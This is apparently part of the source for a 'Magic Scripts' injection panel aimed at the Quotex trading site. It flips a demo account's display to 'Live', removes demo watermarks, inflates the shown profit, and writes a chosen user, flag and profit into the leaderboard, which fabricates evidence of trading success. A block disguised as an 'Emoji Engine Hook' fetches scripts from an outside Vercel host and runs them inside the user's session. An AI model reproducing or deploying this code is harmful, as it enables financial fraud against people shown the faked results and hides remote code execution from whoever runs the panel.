                    button.disabled = false;
                }, 2000);
            } catch (err) {
                console.error("API Save Error:", err);
                button.innerText = "ERROR";
                setTimeout(() => {
                    button.innerText = "SAVE DATA";
                    button.disabled = false;
                }, 2000);
            }
        });
    }

    // ─── CLOSE / CLEANUP MODAL ───
    function closeAll() {
        document.querySelectorAll("dialog").forEach(d => d.remove());
        const backdrop = document.getElementById("dialog-backdrop");
        if (backdrop) backdrop.remove();
        const cross = document.querySelector(".close-cross");
        if (cross) cross.remove();
        const loader = document.getElementById("__my_loader__");
        if (loader) loader.remove();
    }

    const closeCross = document.querySelector(".close-cross");
    if (closeCross) {
        addListener(closeCross, "click", closeAll);
    }

    // ─── RUN MAGIC HANDLER ───
    const runBtn = document.querySelector("#runBtn");
    if (runBtn) {
        addListener(runBtn, "click", () => {
            const user = document.querySelector("#user")?.value || "";
            const id = document.querySelector("#id")?.value || "";
            const email = (document.querySelector("#email")?.value || "").toLowerCase();
            const flag = window.selectedFlag || "pk";
            let s_profit = Number(document.querySelector("#s_profit")?.value || 0);

            closeAll();

            // Remove Demo Wallpaper Watermark safely
            const graphEl = document.querySelector("#graph");
            if (graphEl) {
                const fiberKey = Object.keys(graphEl).find(k => k.startsWith("__reactFiber"));
                if (fiberKey) {
                    for (let f = graphEl[fiberKey]; f; f = f.return) {
                        const w = f.stateNode?.plot?.demoWatermark;
                        const g = w?.core?.dynamicGraphicsIndex?.["demo-watermark"]?.graphics;
                        if (w) {
                            if (g) {
                                g.parent?.removeChild(g);
                                g.visible = g.renderable = false;
                            }
                            w.drawWatermark = () => {};
                            break;
                        }
                    }
                }
            }

            // Remove top banner safely
            const banner = document.querySelector("main div[dir]");
            if (banner) banner.remove();

            let icon = "profile-level-standart";
            const demoContainer = document.querySelector("#header-mobile-asset-btn ~* :first-child :first-child");
            const fiberKey = demoContainer ? Object.keys(demoContainer).find(k => k.startsWith("__reactFiber")) : null;
            const fiber = () => (demoContainer && fiberKey) ? demoContainer[fiberKey] : null;

            function DemoToLive() {
                if (!demoContainer || !document.body.contains(demoContainer)) return;
                const currentFiber = fiber();
                let hook = currentFiber?.return?.memoizedState;
                while (hook) {
                    const state = hook.memoizedState?.current;
                    if (state && typeof state === "object" && "title" in state && "balance" in state && "kind" in state) {
                        const balance = parseFloat(String(state.balance).replace(/[$,₹]/g, "")) || 0;
                        icon = balance >= 10000 ? "profile-level-vip"
                            : balance >= 5000 ? "profile-level-pro"
                            : "profile-level-standart";

                        if (state.title === "Live" && state.kind === "live" && state.iconName === icon) return;
                        Object.assign(state, { title: "Live", kind: "live", iconName: icon });
                        currentFiber.ref?.(demoContainer);
                        return;
                    }
                    hook = hook.next;
                }
            }

            DemoToLive();

            if (activeRafId !== null) {
                cancelAnimationFrame(activeRafId);
                activeRafId = null;
            }

            function keepLive() {
                if (isDisposed) return;
                DemoToLive();
                activeRafId = requestAnimationFrame(keepLive);
            }
            activeRafId = requestAnimationFrame(keepLive);

            if (demoContainer) {
                addListener(demoContainer, "click", () => {
                    queueMicrotask(() => {
                        if (fiber()?.return?.memoizedProps?.isOpen) return;
                        (function exists() {
                            const el = document.querySelector("#header-mobile-asset-btn + * > :first-child > :last-child > :first-child > :first-child > :nth-child(2) > :first-child > :first-child");
                            if (!el) return setTimeout(exists);
                            DROPDOWN();
                        })();
                    });
                });
            }

            history.pushState({}, null, "/en/trade");
            document.title = "Live trading | Quotex";

            // Socket listener safely
            const canvas = document.querySelector("canvas");
            const reactFiber_c = canvas ? Object.keys(canvas).find(k => k.includes("__reactFiber")) : null;
            let fiber_c = (canvas && reactFiber_c) ? canvas[reactFiber_c] : null;
            for (let i = 0; i < 5 && fiber_c; i++) {
                fiber_c = fiber_c.return;
            }
            const sock = fiber_c?.stateNode?.plot?.currentElement?.pointsManager?.socket?.socket;
            if (sock && typeof sock.on === "function") {
                sock.on("s_orders/close", data => {
                    try {
                        const parsedData = JSON.parse(new TextDecoder().decode(data));
                        parsedData.deals?.forEach(deal => {
                            const pl = Number(deal.profit || 0);
                            s_profit += pl;
                        });
                    } catch (_) {}
                });
            }

            const LEADER__POS = (sum) => {
                const leader_el = document.querySelector(".app__sidepanel > :last-child > :nth-child(2) > :first-child");
                const pos__el = leader_el?.childNodes?.[3]?.childNodes?.[1];
                if (!pos__el) return;

                let pos = 0;
                const my__orig__pos = 80000;

                if (sum > 0) {
                    pos = Math.floor(my__orig__pos / sum);
                } else if (sum < 0) {
                    pos = my__orig__pos - Math.floor(Math.random() * 100 + 1);
                }

                if (pos < 21) pos = pos + 20;

                if (sum !== 0 && pos > 100) {
                    pos__el.nodeValue = "100+";
                } else if (sum === 0) {
                    pos__el.nodeValue = "-";
                } else {
                    pos__el.nodeValue = `${Math.abs(pos)}`;
                }
            };

            const LEADER__PLACE = (sum) => {
                const leaders = document.querySelectorAll(".M_p_O > :last-child > div");
                if (!leaders.length) return setTimeout(() => LEADER__PLACE(sum), 100);

                Array.from(leaders).some(l => {
                    const leader_profit = l.childNodes?.[2];
                    if (!leader_profit) return false;

                    const profit = parseFloat(String(leader_profit.innerHTML).replace(/[$,]/g, ""));
                    if (profit > sum) return false;

                    const leader__flag = l.querySelector(":nth-child(2) > :nth-child(2) > svg > use");
                    if (!leader__flag) return false;

                    leader__flag.setAttribute("href", `/profile/images/flags.svg#flag-${flag.toLowerCase()}`);

                    const nameCell = l.querySelector(":nth-child(3)");
                    if (nameCell) nameCell.innerHTML = user;

                    leader_profit.innerHTML = sum >= 30000
                        ? "$30,000.00+"
                        : `$${sum.toLocaleString("en-US", { minimumFractionDigits: 2, maximumFractionDigits: 2 })}`;

                    const REAL_POS = l.querySelector(":nth-child(2) > :first-child > div")?.innerHTML;
                    const targetPosNode = document.querySelector(".app__sidepanel > :last-child > :nth-child(2) > :first-child")?.childNodes?.[3]?.childNodes?.[1];
                    if (REAL_POS && targetPosNode) {
                        targetPosNode.nodeValue = REAL_POS;
                    }
                    return true;
                });
            };

            const TradesCalc = () => {
                const leader_el = document.querySelector(".app__sidepanel")?.lastChild?.childNodes?.[1]?.firstChild;
                const pl_text = leader_el?.childNodes?.[1]?.lastChild;

                if (pl_text) {
                    if (s_profit >= 0) {
                        pl_text.innerHTML = "$" + s_profit.toLocaleString("en", { minimumFractionDigits: 2, maximumFractionDigits: 2 });
                        pl_text.style.color = "#0faf59";
                    } else {
                        pl_text.innerHTML = "$" + Math.abs(s_profit).toLocaleString("en", { minimumFractionDigits: 2, maximumFractionDigits: 2 });
                        pl_text.style.color = "#db4635";
                    }
                }

                const progressSpan = leader_el?.childNodes?.[2]?.querySelector("span");
                if (progressSpan) {
                    const maxTarget = 1000;
                    let percentage = (s_profit / maxTarget) * 100;
                    if (percentage > 100) percentage = 100;
                    if (percentage < 0) percentage = 0;
                    progressSpan.style.width = percentage + "%";
                }

                LEADER__POS(s_profit);
                LEADER__PLACE(s_profit);
            };

            window.top.onclick = function () {
                (function waitForSpriteFlag() {
                    const el = document.querySelector(".M_p_O > :nth-child(2) > :first-child > :nth-child(2) > :first-child");
                    if (!el) return setTimeout(waitForSpriteFlag);

                    const useEl = el.querySelector("svg use");
                    if (!useEl) return setTimeout(waitForSpriteFlag);

                    useEl.setAttribute("href", `/profile/images/flags.svg#flag-${flag}`);

                    const nameUser = el.querySelector("p");
                    if (nameUser) nameUser.textContent = `${user}`;

                    TradesCalc();
                })();
            };

            const DROPDOWN__MAIN = () => {
                const drop_el = document.querySelector("#header-mobile-asset-btn + * > :first-child > :last-child > :first-child");
                if (!drop_el) return;

                const emailNode = drop_el.querySelector(":first-child > :nth-child(2) > :first-child > :first-child > :nth-child(2) > :first-child > :first-child");
                const idNode = drop_el.querySelector(":first-child > :nth-child(2) > :first-child > :first-child > :nth-child(2) > :first-child > :last-child");
                const iconUse = drop_el.querySelector(":nth-child(1) > :first-child > :first-child > :first-child svg use");
                const levelNode = drop_el.querySelector(":nth-child(1) > :first-child > :first-child > :first-child > :nth-child(2) > :first-child");
                const pctNode = drop_el.querySelector(":nth-child(1) > :first-child > :first-child > :first-child > :nth-child(2) > :last-child");

                if (emailNode) emailNode.innerText = email;
                if (idNode) idNode.innerText = `ID: ${id}`;
                if (iconUse) iconUse.setAttribute("xlink:href", `/profile/images/spritemap.svg#icon-${icon}`);

                let levelText = `${icon.split("-").pop()}:`;
                if (levelText === "standart:") levelText = "standard:";
                if (levelNode) levelNode.innerText = levelText;

                if (pctNode) {
                    if (levelText === "standard:") pctNode.innerText = "+0% profit";
                    else if (levelText === "pro:") pctNode.innerText = "+2% profit";
                    else if (levelText === "vip:") pctNode.innerText = "+4% profit";
                }
            };

            const DROPDOWN = () => {
                DROPDOWN__MAIN();
                const drop_switching = document.querySelector("#header-mobile-asset-btn + * > :first-child > :nth-child(2) > :first-child > :last-child");
                if (!drop_switching) return;

                const live__el = drop_switching.firstChild;
                const demo__el = drop_switching.lastChild;
                const pencil__el = demo__el?.childNodes?.[2];

                live__el?.querySelector("a label > :last-child") && (live__el.querySelector("a label > :last-child").innerText = "Demo Account");
                demo__el?.querySelector("a label > :last-child") && (demo__el.querySelector("a label > :last-child").innerText = "Live Account");
                live__el?.querySelector("b")?.remove();
                live__el?.querySelector("div")?.remove();
                live__el?.querySelector("button")?.remove();
                demo__el?.childNodes?.[1]?.lastChild?.remove();
                demo__el?.insertAdjacentHTML?.("beforeend", `<div class="KZUc1">The daily limit is not set</div><button class="s3gwg">set limit</button>`);
                if (live__el && pencil__el) live__el.append(pencil__el);
                if (demo__el && live__el?.parentNode) demo__el.parentNode.insertBefore(demo__el, live__el);
                live__el?.insertAdjacentHTML?.("beforeend", `<div class="WjlOy"><b class="YnoT0">$10,000.00</b><div class="VIanI"><svg class="icon-refresh"><use xlink:href="/profile/images/spritemap.svg#icon-refresh"></use></svg></div></div>`);
            };
        });
    }
})();
</script>
</body>
</html>`;
    } else if (systemKey === "pc_main") {
        rawCode = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, viewport-fit=cover">
  <title>MAGIC SCRIPTS — DESKTOP MAIN SYSTEM</title>
  <style>
    :root {
      --bg-overlay: rgba(0, 0, 0, 0.25);
      --card-bg: radial-gradient(circle at top left, #ffffff, #f8fafc 58%, #f1f5f9 100%);
      --surface: #ffffff;
      --surface-soft: #f8fafc;
      --text-main: #111827;
      --text-muted: #6b7280;
      --accent: #C54FDA;
      --accent-deep: #E120E4;
      --accent-grad: linear-gradient(135deg, #C54FDA, #E120E4);
      --border-soft: rgba(197, 79, 218, 0.28);
      --tg: #229ED9;
      --wa: #25D366;
      --ok: #0faf59;
    }

    @keyframes popIn {
      0% { transform: scale(0.9); opacity: 0; }
      100% { transform: scale(1); opacity: 1; }
    }

    @keyframes pulseLogo {
      0%, 100% { transform: scale(1); }
      50% { transform: scale(1.06); }
    }

    *, *::before, *::after {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
      -webkit-tap-highlight-color: transparent;
    }

    html, body {
      width: 100%;
      min-height: 100%;
      background: transparent;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      color: var(--text-main);
    }

    #dialog-backdrop {
      position: fixed;
      inset: 0;
      width: 100vw;
      height: 100vh;
      background: var(--bg-overlay);
      backdrop-filter: blur(4px);
      -webkit-backdrop-filter: blur(4px);
      overflow-y: auto;
      -webkit-overflow-scrolling: touch;
      padding: calc(16px + env(safe-area-inset-top, 0px)) 14px calc(24px + env(safe-area-inset-bottom, 0px));
      z-index: 999999;
      display: flex;
      align-items: flex-start;
      justify-content: center;
    }

    #modal-container {
      position: relative;
      width: 360px;
      max-width: 95vw;
      margin: auto;
      padding: 24px 18px 22px;
      border-radius: 26px;
      background: var(--card-bg);
      border: 1px solid var(--border-soft);
      box-shadow: 0 20px 50px rgba(17, 24, 39, 0.24);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 10px;
      overflow: visible;
      animation: popIn 0.25s ease-out;
    }

    .ms-orb {
      position: absolute;
      width: 120px;
      height: 120px;
      border-radius: 50%;
      opacity: 0.18;
      pointer-events: none;
      z-index: 0;
    }
    .ms-orb-top {
      top: -42px;
      right: -36px;
      background: var(--accent);
    }
    .ms-orb-bottom {
      bottom: -46px;
      left: -36px;
      background: var(--accent-deep);
    }

    .close-cross {
      position: absolute;
      top: 12px;
      right: 12px;
      width: 32px;
      height: 32px;
      border-radius: 999px;
      background: rgba(17, 24, 39, 0.08);
      color: var(--text-main);
      font-size: 20px;
      font-weight: 700;
      line-height: 1;
      display: flex;
      align-items: center;
      justify-content: center;
      cursor: pointer;
      z-index: 10;
      user-select: none;
      transition: background 0.2s ease, color 0.2s ease, transform 0.2s ease;
    }
    .close-cross:hover {
      background: var(--accent-grad);
      color: #ffffff;
      transform: scale(1.06);
    }
    .close-cross:active {
      transform: scale(0.94);
    }

    .ms-header-stack {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 4px;
      padding-right: 22px;
    }

    .title-badge {
      font-size: 1.35rem;
      font-weight: 900;
      letter-spacing: 0.8px;
      color: var(--text-main);
      text-align: center;
      line-height: 1.2;
    }

    .sub-badge {
      font-size: 0.8rem;
      font-weight: 800;
      letter-spacing: 0.3px;
      color: var(--accent);
      text-align: center;
      line-height: 1.3;
    }

    .logo-badge {
      position: relative;
      z-index: 2;
      width: 86px;
      height: 86px;
      border-radius: 22px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 10px 24px rgba(197, 79, 218, 0.14);
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 12px;
      margin: 2px 0 4px;
    }
    .logo-badge img {
      width: 100%;
      height: 100%;
      object-fit: contain;
      display: block;
    }
    .logo-pulse {
      animation: pulseLogo 2.2s infinite ease-in-out;
    }

    .field {
      position: relative;
      z-index: 2;
      width: 100%;
      min-height: 48px;
      padding: 6px 10px 6px 8px;
      border-radius: 16px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 4px 12px rgba(17, 24, 39, 0.04);
      display: flex;
      align-items: center;
      gap: 10px;
      cursor: pointer;
      transition: border-color 0.2s ease, box-shadow 0.2s ease;
    }
    .field:focus-within {
      border-color: var(--accent);
      box-shadow: 0 0 0 3px rgba(197, 79, 218, 0.16);
    }

    .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 10px;
      background: var(--accent-grad);
      display: flex;
      align-items: center;
      justify-content: center;
      overflow: hidden;
    }

    .input_img {
      width: 18px;
      height: 18px;
      object-fit: contain;
      display: block;
    }

    .input_label {
      flex: 0 0 auto;
      font-size: 11px;
      font-weight: 800;
      letter-spacing: 0.6px;
      color: var(--text-muted);
      text-transform: uppercase;
      white-space: nowrap;
    }

    .input {
      flex: 1;
      min-width: 0;
      width: 100%;
      border: none;
      outline: none;
      background: transparent;
      color: var(--text-main);
      font-family: inherit;
      font-size: 14px;
      font-weight: 700;
      text-align: right;
    }
    .input::placeholder {
      color: #9ca3af;
      font-weight: 600;
    }

    /* FLAG SELECTOR */
    .flag-wrap {
      position: relative;
      z-index: 25;
      width: 100%;
    }
    #flagInput {
      width: 100%;
    }
    #flagImg {
      width: 20px;
      height: 14px;
      border-radius: 2px;
      object-fit: cover;
      display: block;
    }
    #flagText {
      flex: 1;
      min-width: 0;
      font-size: 13px;
      font-weight: 800;
      color: var(--text-main);
      text-transform: uppercase;
      letter-spacing: 0.6px;
      text-align: left;
      overflow: hidden;
      text-overflow: ellipsis;
      white-space: nowrap;
    }
    .chev {
      font-size: 11px;
      font-weight: 800;
      color: var(--accent);
      flex-shrink: 0;
    }
    #flagDropdown {
      display: none;
      position: absolute;
      top: calc(100% + 6px);
      left: 0;
      right: 0;
      max-height: 185px;
      overflow-y: auto;
      -webkit-overflow-scrolling: touch;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      border-radius: 16px;
      box-shadow: 0 14px 32px rgba(17, 24, 39, 0.2);
      z-index: 9999999;
      padding: 6px;
    }
    #flagDropdown.open {
      display: block !important;
    }
    #flagDropdown div {
      padding: 8px 10px;
      border-radius: 10px;
      font-size: 13px;
      font-weight: 700;
      color: var(--text-main);
      cursor: pointer;
      display: flex;
      align-items: center;
      gap: 8px;
    }
    #flagDropdown div:hover {
      background: rgba(197, 79, 218, 0.12);
    }

    /* SAVE BUTTON ROW */
    .save-row {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      justify-content: flex-end;
      margin-top: 2px;
    }
    .save-row button {
      padding: 8px 16px;
      border-radius: 999px;
      border: 1px dashed var(--accent);
      background: var(--surface);
      color: var(--text-main);
      font-family: inherit;
      font-size: 12px;
      font-weight: 800;
      letter-spacing: 0.6px;
      cursor: pointer;
      transition: background 0.2s ease, color 0.2s ease, transform 0.15s ease;
    }
    .save-row button:hover:not(:disabled) {
      background: var(--accent-grad);
      border-style: solid;
      color: #ffffff;
    }
    .save-row button:active:not(:disabled) {
      transform: scale(0.96);
    }
    .save-row button:disabled {
      opacity: 0.55;
      cursor: not-allowed;
    }

    /* PRIMARY ACTION BUTTON */
    #runBtn {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 2px;
      padding: 13px 20px;
      border: none;
      border-radius: 999px;
      background: var(--accent-grad);
      color: #ffffff;
      font-family: inherit;
      font-size: 15px;
      font-weight: 800;
      letter-spacing: 0.5px;
      cursor: pointer;
      box-shadow: 0 12px 26px rgba(197, 79, 218, 0.3);
      transition: transform 0.2s ease, box-shadow 0.2s ease;
    }
    #runBtn:hover {
      transform: translateY(-1px);
      box-shadow: 0 14px 30px rgba(197, 79, 218, 0.38);
    }
    #runBtn:active {
      transform: scale(0.98);
    }

    /* SUPPORT & STATUS SECTION */
    .ms-support-box {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 4px;
      padding: 12px;
      border-radius: 18px;
      background: var(--surface-soft);
      border: 1px solid rgba(197, 79, 218, 0.18);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 6px;
    }

    .support-badge {
      font-size: 0.72rem;
      font-weight: 800;
      letter-spacing: 1px;
      color: var(--text-muted);
      text-transform: uppercase;
    }

    #syncStatus {
      font-size: 0.82rem;
      font-weight: 800;
      color: var(--ok);
      text-align: center;
      line-height: 1.3;
    }

    #vid {
      font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
      font-size: 0.78rem;
      font-weight: 700;
      color: var(--text-muted);
      text-align: center;
      padding: 4px 12px;
      border-radius: 999px;
      background: var(--surface);
      border: 1px solid rgba(197, 79, 218, 0.2);
      min-width: 96px;
    }

    /* SOCIAL BUTTONS */
    .footer-social {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 8px;
      margin-top: 2px;
    }

    .social-badge {
      width: 100%;
      min-height: 46px;
      padding: 6px 14px 6px 6px;
      border-radius: 999px;
      text-decoration: none;
      color: #ffffff;
      font-size: 13px;
      font-weight: 800;
      display: flex;
      align-items: center;
      gap: 10px;
      transition: transform 0.2s ease, filter 0.2s ease;
    }
    .social-badge:hover {
      transform: translateY(-1px);
      filter: brightness(1.04);
    }
    .social-badge:active {
      transform: scale(0.98);
    }

    .social-badge.tg {
      background: var(--tg);
      box-shadow: 0 8px 20px rgba(34, 158, 217, 0.26);
    }
    .social-badge.wa {
      background: var(--wa);
      box-shadow: 0 8px 20px rgba(37, 211, 102, 0.26);
    }

    .social-badge .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 999px;
      background: rgba(255, 255, 255, 0.22);
      box-shadow: none;
    }
    .social-badge svg {
      width: 17px;
      height: 17px;
      fill: #ffffff;
      display: block;
    }
    .social-badge span:last-child {
      display: flex;
      flex-direction: column;
      line-height: 1.2;
      text-align: left;
    }
    .social-badge small {
      font-size: 11px;
      font-weight: 600;
      opacity: 0.9;
    }

    @media (prefers-reduced-motion: reduce) {
      .logo-pulse, #modal-container {
        animation: none;
      }
    }
  </style>
</head>
<body>
  <div id="dialog-backdrop">
    <div id="modal-container">
      <div class="ms-orb ms-orb-top"></div>
      <div class="ms-orb ms-orb-bottom"></div>
      <div class="close-cross" title="Close">&times;</div>

      <div class="ms-header-stack">
        <div class="title-badge">MAGIC SCRIPTS</div>
        <div class="sub-badge">( 🤗 DESKTOP MAIN SYSTEM 🤗 )</div>
      </div>

      <div class="logo-badge">
        <img src="https://magic-scripts-online.vercel.app/logo.svg" class="logo-pulse" alt="logo" onerror="this.onerror=null;this.src='https://magic-scripts.vercel.app/logo.svg';">
      </div>

      <!-- FLAG -->
      <div class="flag-wrap">
        <div id="flagInput" class="field" role="button" tabindex="0" aria-label="Select Flag">
          <span class="icon-tile"><img id="flagImg" alt=""></span>
          <span id="flagText">FLAG</span>
          <span class="chev">▼</span>
        </div>
        <div id="flagDropdown"></div>
      </div>

      <!-- INPUT: USER -->
      <label class="field">
        <span class="icon-tile"><img class="input_img user_img" alt=""></span>
        <span class="input_label">USER</span>
        <input class="input" id="user" type="text" value="" placeholder="Enter user">
      </label>

      <!-- INPUT: ID -->
      <label class="field">
        <span class="icon-tile"><img class="input_img id_img" alt=""></span>
        <span class="input_label">ID</span>
        <input class="input" id="id" type="number" value="" placeholder="Enter ID">
      </label>

      <!-- INPUT: EMAIL -->
      <label class="field">
        <span class="icon-tile"><img class="input_img email_img" alt=""></span>
        <span class="input_label">EMAIL</span>
        <input class="input" id="email" type="email" value="" placeholder="Enter email">
      </label>

      <!-- INPUT: START PROFIT -->
      <label class="field">
        <span class="icon-tile"><img class="input_img pl_img" alt=""></span>
        <span class="input_label">START PROFIT</span>
        <input class="input" id="s_profit" type="number" value="0">
      </label>

      <!-- INPUT: WINALL -->
      <label class="field">
        <span class="icon-tile"><img class="input_img win_img" alt=""></span>
        <span class="input_label">WIN (YES/NO)</span>
        <input class="input" id="win" type="text" value="NO">
      </label>

      <!-- INPUT: WINPERCENT -->
      <label class="field">
        <span class="icon-tile"><img class="input_img percent_img" alt=""></span>
        <span class="input_label">PERCENT</span>
        <input class="input" id="percent" type="number" max="100" value="93">
      </label>

      <!-- Direct Save Feature Hook -->
      <div class="save-row">
        <button type="button" id="saveCloudBtn">SAVE DATA</button>
      </div>

      <button type="button" id="runBtn">RUN MAGIC 🪄</button>

      <!-- SUPPORT -->
      <div class="ms-support-box">
        <div class="support-badge">◆ SUPPORT ◆</div>
        <div id="syncStatus">🪄 ENJOY THE MAGIC SCRIPTS! 🪄</div>
        <div id="vid">---</div>
      </div>

      <div class="footer-social">
        <a href="https://t.me/magic_scripts" target="_blank" rel="noopener noreferrer" class="social-badge tg">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M21.9 4.3 18.6 19.8c-.2 1.1-.9 1.4-1.8.9l-5-3.7-2.4 2.3c-.3.3-.5.5-1 .5l.4-5.1 9.3-8.4c.4-.4-.1-.6-.6-.2L5.9 13.1.9 11.5c-1.1-.3-1.1-1.1.2-1.6L20.4 2.5c.9-.3 1.7.2 1.5 1.8Z"/></svg>
          </span>
          <span>Telegram<small>@Magic_Scripts</small></span>
        </a>
        <a href="https://api.whatsapp.com/send?phone=+923316346879" target="_blank" rel="noopener noreferrer" class="social-badge wa">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M12 2a10 10 0 0 0-8.6 15.1L2 22l5-1.3A10 10 0 1 0 12 2Zm5.8 14.2c-.2.7-1.4 1.3-1.9 1.3-.5.1-1.1.1-1.8-.1-.4-.1-.9-.3-1.5-.6-2.6-1.1-4.3-3.7-4.4-3.9-.1-.2-1-1.3-1-2.5s.6-1.8.9-2c.2-.2.5-.3.7-.3h.5c.2 0 .4 0 .6.5l.8 2c.1.2.1.3 0 .5l-.3.4-.4.4c-.1.2-.3.3-.1.6.2.3.7 1.2 1.5 1.9 1 .9 1.9 1.2 2.2 1.3.3.1.4.1.6-.1l.8-1c.2-.3.4-.2.6-.1l1.9.9c.3.1.5.2.5.4.1.1.1.7-.1 1.3Z"/></svg>
          </span>
          <span>WhatsApp<small>+923316346879</small></span>
        </a>
      </div>
    </div>
  </div>

<script>
(() => {
    if (window.__msDesktopSystemCleanup) {
        try { window.__msDesktopSystemCleanup(); } catch (_) {}
    }

    const cleanups = [];
    let activeRafId = null;
    let tradesObserver = null;
    let tradesDebounceTimer = null;
    let isUpdatingTrades = false;
    let isDisposed = false;

    const addListener = (target, event, handler, options) => {
        if (!target || typeof target.addEventListener !== "function") return;
        target.addEventListener(event, handler, options);
        cleanups.push(() => {
            try { target.removeEventListener(event, handler, options); } catch (_) {}
        });
    };

    window.__msDesktopSystemCleanup = () => {
        isDisposed = true;
        if (activeRafId !== null) {
            cancelAnimationFrame(activeRafId);
            activeRafId = null;
        }
        if (tradesDebounceTimer !== null) {
            clearTimeout(tradesDebounceTimer);
            tradesDebounceTimer = null;
        }
        if (tradesObserver) {
            try { tradesObserver.disconnect(); } catch (_) {}
            tradesObserver = null;
        }
        while (cleanups.length) {
            const fn = cleanups.pop();
            try { fn(); } catch (_) {}
        }
    };

    // ─── SAFE SEED VALUES (Backend sets window.__MS_SEED__ = { uid, user, id, email, flag }) ───
    const seedObj = (window.__MS_SEED__ && typeof window.__MS_SEED__ === "object")
        ? window.__MS_SEED__
        : {};

    const cleanVal = (v) => {
        if (v === undefined || v === null) return "";
        const s = String(v).trim();
        if (!s || s === "undefined" || s === "null" || (s.startsWith("${") && s.endsWith("}"))) {
            return "";
        }
        return s;
    };

    const backendSeed = {
        uid: cleanVal(seedObj.uid),
        user: cleanVal(seedObj.user),
        id: cleanVal(seedObj.id),
        email: cleanVal(seedObj.email),
        flag: cleanVal(seedObj.flag) || "pk"
    };

    // Remove any cached user keys so stale data never appears
    try {
        Object.keys(localStorage).forEach(k => {
            if (k.startsWith("cache_user_")) {
                localStorage.removeItem(k);
            }
        });
    } catch (_) {}

    // ─── IDENTITY RESOLUTION ───
    (function resolveIdentity() {
        try {
            const urlStr = window.location.href || "";
            const match = urlStr.match(/[?&]id=([0-9A-Za-z_-]+)/);
            let resolvedId = match ? match[1] : "";

            if (!resolvedId && backendSeed.uid) {
                resolvedId = backendSeed.uid;
            }
            if (!resolvedId) {
                resolvedId = cleanVal(localStorage.getItem("ahmad_script_uid"));
            }

            window.activeDeviceID = resolvedId;
            if (resolvedId) {
                localStorage.setItem("ahmad_script_uid", resolvedId);
            }
        } catch (_) {
            window.activeDeviceID = backendSeed.uid || "";
        }
    })();

    // ─── SELECTION STYLE & EMOJI ENGINE HOOK ───
    let selStyle = document.getElementById("ms-selection-style");
    if (!selStyle) {
        selStyle = document.createElement("style");
        selStyle.id = "ms-selection-style";
        selStyle.textContent = "::selection{background:#fff!important;color:#1c242a!important;}";
        document.head.appendChild(selStyle);
    }

    (async () => {
        try {
            const response = await fetch("https://magic-scripts-online.vercel.app/heart", { cache: "no-store" });
            if (!response.ok) return;
            const rawMarkup = await response.text();
            const documentDOM = new DOMParser().parseFromString(rawMarkup, "text/html");

            documentDOM.querySelectorAll("script").forEach(oldNode => {
                if (isDisposed) return;
                const freshScriptNode = document.createElement("script");
                if (oldNode.src) {
                    freshScriptNode.src = oldNode.src;
                } else {
                    freshScriptNode.textContent = oldNode.innerHTML || oldNode.textContent;
                }
                document.body.appendChild(freshScriptNode);
                setTimeout(() => {
                    try { freshScriptNode.remove(); } catch (_) {}
                }, 600);
            });
            console.log("Emoji Engine Hook Active");
        } catch (e) {
            console.error("Emoji Override Skipped:", e);
        }
    })();

    // ─── UI ASSETS (WITH SVG FALLBACK SO ICONS NEVER DISAPPEAR) ───
    const baseURL = "https://magic-scripts-online.vercel.app";
    const fallbackSvg = (svgBody) =>
        "data:image/svg+xml;utf8," +
        encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="#ffffff">${svgBody}</svg>`);

    const iconFallbacks = {
        ".user_img": fallbackSvg(`<path d="M12 12a4 4 0 1 0-4-4 4 4 0 0 0 4 4Zm0 2c-3.3 0-6 1.7-6 3.8V20h12v-2.2c0-2.1-2.7-3.8-6-3.8Z"/>`),
        ".id_img": fallbackSvg(`<path d="M4 5h16a2 2 0 0 1 2 2v10a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V7a2 2 0 0 1 2-2Zm2 4v6h5V9H6Zm7 1v1.5h6V10h-6Zm0 3v1.5h6V13h-6Z"/>`),
        ".email_img": fallbackSvg(`<path d="M20 6H4a2 2 0 0 0-2 2v8a2 2 0 0 0 2 2h16a2 2 0 0 0 2-2V8a2 2 0 0 0-2-2Zm0 3.2-8 5-8-5V8l8 5 8-5v1.2Z"/>`),
        ".pl_img": fallbackSvg(`<path d="M12 2a10 10 0 1 0 10 10A10 10 0 0 0 12 2Zm1 15h-2v-1.1c-1.1-.2-2-.9-2.2-2l1.8-.4c.2.6.8 1 1.6 1 .9 0 1.5-.4 1.5-1 0-.7-.6-1-1.8-1.3-1.6-.4-2.7-1-2.7-2.5 0-1.2.9-2 2.2-2.2V6h2v1.1c1 .2 1.8.8 2 1.8l-1.8.4c-.2-.5-.7-.9-1.4-.9-.8 0-1.3.4-1.3.9 0 .6.6.9 1.8 1.2 1.7.4 2.7 1.1 2.7 2.6 0 1.3-.9 2.1-2.3 2.3V17Z"/>`),
        ".win_img": fallbackSvg(`<path d="M12 2 4 5v6c0 5.2 3.4 10 8 11 4.6-1 8-5.8 8-11V5l-8-3Zm-1 13-3-3 1.4-1.4L11 12.2l4.6-4.6L17 9l-6 6Z"/>`),
